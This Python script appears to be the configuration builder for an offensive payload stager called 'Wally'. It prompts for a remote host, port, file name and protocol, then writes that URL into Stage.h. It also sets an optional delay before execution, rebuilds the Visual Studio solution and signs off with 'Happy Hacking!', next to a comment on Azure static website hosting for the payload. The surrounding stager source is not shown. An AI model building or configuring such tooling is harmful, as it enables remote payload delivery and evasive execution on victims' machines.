import os

from modules.builder import build_project
from modules.helpers import (
    format_url_to_wchar,
    get_local_ip,
    read_config,
    check_config_exists,
    format_url_to_wchar,
)
from modules.write_config import write_config, write_to_stage_h, write_to_options_h

MY_DIR = os.path.dirname(os.path.abspath(__file__))
JSON_CONFIG_PATH = os.path.join(MY_DIR, "config.json")
WALLY_DIR_PATH = os.path.abspath(os.path.join(MY_DIR, ".."))
WALLY_SLN_PATH = os.path.join(WALLY_DIR_PATH, "Wally.sln")


def prompt_config():
    local_ip = get_local_ip()
    if local_ip:
        print(f"[+] Detected local IP address: {local_ip}")
        use_local_ip = (
            input("Would you like to use this local IP as the host? (y/n): ")
            .strip()
            .lower()
        )
        if use_local_ip == "y":
            host = f"{local_ip}"
        else:
            host = input("Enter the host: ")
    else:
        print("Could not detect the local IP address.")
        host = input("Enter the host: ")

    # Input the URL
    filename = input("Enter the file name: ")
    port = input("Enter the port (<Enter> for 80): ")
    if port == "":
        port = 80
    method = input("Enter the method (http/https): ")
    url = f"{method}://{host}:{port}/{filename}"
    formatted_url = format_url_to_wchar(url)

    # Additional configs
    print("[+] Additional configuration:")
    delay = {"enabled": False, "duration_m": 0, "duration_s": 0}

    delay_reply = input("Would you like to add delay execution? (y/n)")
    if delay_reply == "y":
        delay["enabled"] = True
        delay["duration_s"] = int(input("Enter the duration (in seconds)").strip())
        delay["duration_m"] = delay["duration_s"] / 60
    else:
        print("[!] Delay not chosen, ignoring.")

    ## WRITING TO WALLY FILES
    ## TODO - JINJA2 Templates
    write_to_stage_h(formatted_url, WALLY_DIR_PATH)
    print("[+] Stage.h updated.\n")

    write_to_options_h(delay, WALLY_PATH=WALLY_DIR_PATH)
    print("[+] Options.h updated.\n")
    write_config(host, filename, port, method, delay, JSON_CONFIG_PATH)


def main():
    result = check_config_exists(JSON_CONFIG_PATH)
    if result == True:
        use_previous_config = (
            input("Would you like to use the previous config (y/n): ").strip().lower()
        )
        if use_previous_config == "y":
            config = read_config(JSON_CONFIG_PATH)
            host = config["host"]
            port = config["port"]
            filename = config["filename"]
            method = config["method"]
            delay = config["delay"]
            url = f"{method}://{host}:{port}/{filename}"
            formatted_url = format_url_to_wchar(url)
            write_to_stage_h(formatted_url, WALLY_DIR_PATH)
            write_to_options_h(delay, WALLY_DIR_PATH)
            print("[+] Previous configuration kept. \n")
        else:
            prompt_config()
    else:
        prompt_config()

    print("[+] Rebuilding the project...")
    build_project(WALLY_SLN_PATH)

    print("[+] Happy Hacking!")
    # REMEMBER FORMAT OF AZURE STATIC WEBSITE
    # https://<storage_acc_name>.z13.web.core.windows.net


if __name__ == "__main__":
    main()
